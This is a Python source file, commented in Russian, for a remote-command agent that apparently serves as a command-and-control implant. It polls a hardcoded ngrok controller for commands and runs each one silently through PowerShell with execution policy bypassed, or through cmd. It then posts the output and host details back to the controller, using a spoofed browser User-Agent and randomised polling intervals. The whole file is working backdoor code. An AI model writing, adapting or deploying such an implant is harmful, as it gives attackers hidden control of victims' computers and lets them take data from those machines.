import requests
import subprocess
import platform
import time
import random
import logging
import os
import sys
from datetime import datetime

# Логирование в файл (работает даже со скрытой консолью)
ENABLE_LOGGING = False
LOG_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "agent.log")
if ENABLE_LOGGING:
    logging.basicConfig(
        filename=LOG_FILE,
        level=logging.INFO,
        format='%(asctime)s [%(levelname)s] %(message)s'
    )
else:
    logging.disable(logging.CRITICAL)

logger = logging.getLogger(__name__)

def log_info(message):
    if ENABLE_LOGGING:
        logger.info(message)


def log_error(message, exc_info=False):
    if ENABLE_LOGGING:
        logger.error(message, exc_info=exc_info)

# ЗАМЕНИТЕ НА СВОЙ АКТУАЛЬНЫЙ NGROK URL!
CONTROLLER_URL = "https://47ef-185-78-137-223.ngrok-free.app"
POLL_INTERVAL_MIN = 3
POLL_INTERVAL_MAX = 7
TIMEOUT = 15

""" 
PREVIOUS ONLY CMD FUNCTION

def execute_command(cmd):
    creationflags = 0x08000000 if platform.system() == "Windows" else 0
    
    # Порядок выполнения: сначала PowerShell, при неудаче/отсутствии → CMD
    engines = [
        (['powershell', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-Command', cmd], 'utf-8'),
        (['cmd', '/c', cmd], 'cp866')
    ]

    for exec_cmd, enc in engines:
        try:
            result = subprocess.run(
                exec_cmd,
                capture_output=True,
                text=True,
                encoding=enc,
                errors='replace',
                creationflags=creationflags,
                timeout=20
            )
            return result.stdout, result.stderr
        except FileNotFoundError:
            # Интерпретатор не найден в PATH/system32, пробуем следующий
            continue
        except subprocess.TimeoutExpired:
            return "", "[!] Превышено время выполнения команды (20 сек)"
        except Exception as e:
            # Если PowerShell упал из-за политик/доступа, переключаемся на CMD
            if 'powershell' in exec_cmd[0].lower():
                continue
            return "", f"[!] Ошибка выполнения: {e}"

    return "", "[!] Не удалось выполнить команду: отсутствуют PowerShell и CMD"
"""

def decode_bytes(data_bytes, preferred_encoding):
    if not data_bytes:
        return ""
    
    # ИСПРАВЛЕНО: utf-16-le перенесен в самый конец. 
    # Добавлен cp1251 (ANSI Windows). 
    encodings_to_try = [
        preferred_encoding, 
        'utf-8-sig', 
        'utf-8', 
        'cp866',   # Русская OEM (консоль)
        'cp1251',  # Русская ANSI (Windows)
        'utf-16-le'
    ]
    
    # Убираем дубликаты, сохраняя порядок
    unique_encodings = list(dict.fromkeys(encodings_to_try))

    for enc in unique_encodings:
        try:
            decoded = data_bytes.decode(enc, errors='strict')
            
            # Защита от ложного срабатывания utf-16-le на однобайтовых кодировках.
            # UTF-16LE для латиницы/кириллицы почти всегда содержит нулевые байты (\x00).
            # Если их нет, значит это не UTF-16, а просто совпадение байтов.
            if enc == 'utf-16-le' and b'\x00' not in data_bytes:
                continue 
                
            return decoded
        except (UnicodeDecodeError, Exception):
            continue

    # Крайний случай: используем предпочитаемую кодировку с заменой ошибок
    return data_bytes.decode(preferred_encoding, errors='replace')


def execute_command(cmd):
    creationflags = 0x08000000 if platform.system() == "Windows" else 0
    
    # ОПТИМИЗАЦИЯ: Принудительно заставляем PowerShell использовать UTF-8 для ввода и вывода.
    # Это избавляет от необходимости угадывать кодировку для сложных команд.
    ps_wrapper = f"[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; [Console]::InputEncoding = [System.Text.Encoding]::UTF8; $OutputEncoding = [System.Text.Encoding]::UTF8; {cmd}"
    
    engines = [
        (['powershell', '-NoProfile', '-ExecutionPolicy', 'Bypass', '-Command', ps_wrapper], 'utf-8'),
        (['cmd', '/c', cmd], 'cp866')
    ]

    for exec_cmd, enc in engines:
        try:
            result = subprocess.run(
                exec_cmd,
                capture_output=True,
                text=False,
                creationflags=creationflags,
                timeout=20
            )
            stdout = decode_bytes(result.stdout, enc)
            stderr = decode_bytes(result.stderr, enc)
            return stdout, stderr
        except FileNotFoundError:
            continue
        except subprocess.TimeoutExpired: 
            return "", "[!] Превышено время выполнения команды (20 сек)"
        except Exception as e:
            if 'powershell' in exec_cmd[0].lower():
                continue
            return "", f"[!] Ошибка выполнения: {e}"

    return "", "[!] Не удалось выполнить команду: отсутствуют PowerShell и CMD"


def poll_and_execute():
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Accept": "application/json",
        "ngrok-skip-browser-warning": "true"
    }

    log_info("[+] Агент запущен. Ожидание команд...")
    print("[+] Агент запущен. Логи пишутся в agent.log если включено.")

    while True:
        try:
            resp = requests.get(f"{CONTROLLER_URL}/command", headers=headers, timeout=TIMEOUT)
            resp.raise_for_status()

            try:
                data = resp.json()
            except ValueError:
                # Ngrok Free иногда возвращает HTML-страницу вместо JSON
                log_error(f"[!] Контроллер вернул не JSON. Ответ: {resp.text[:200]}")
                time.sleep(5)
                continue

            cmd = data.get("cmd")
            if cmd:
                log_info(f"[+] Получена команда: {cmd}")
                stdout, stderr = execute_command(cmd)

                payload = {
                    "timestamp": datetime.now().isoformat(),
                    "machine_info": f"{platform.node()} ({platform.platform()})",
                    "command": cmd,
                    "stdout": stdout,
                    "stderr": stderr
                }
                post_resp = requests.post(f"{CONTROLLER_URL}/result", json=payload, headers=headers, timeout=TIMEOUT)
                post_resp.raise_for_status()
                log_info("[+] Результат успешно отправлен.")

        except requests.exceptions.HTTPError as e:
            log_error(f"[!] HTTP ошибка: {e}")
        except requests.exceptions.RequestException as e:
            log_error(f"[!] Ошибка сети: {e}")
        except Exception as e:
            log_error(f"[!] Критическая ошибка: {e}", exc_info=True)

        time.sleep(random.uniform(POLL_INTERVAL_MIN, POLL_INTERVAL_MAX))

if __name__ == "__main__":
    try:
        poll_and_execute()
    except KeyboardInterrupt:
        log_info("[*] Клиент остановлен.")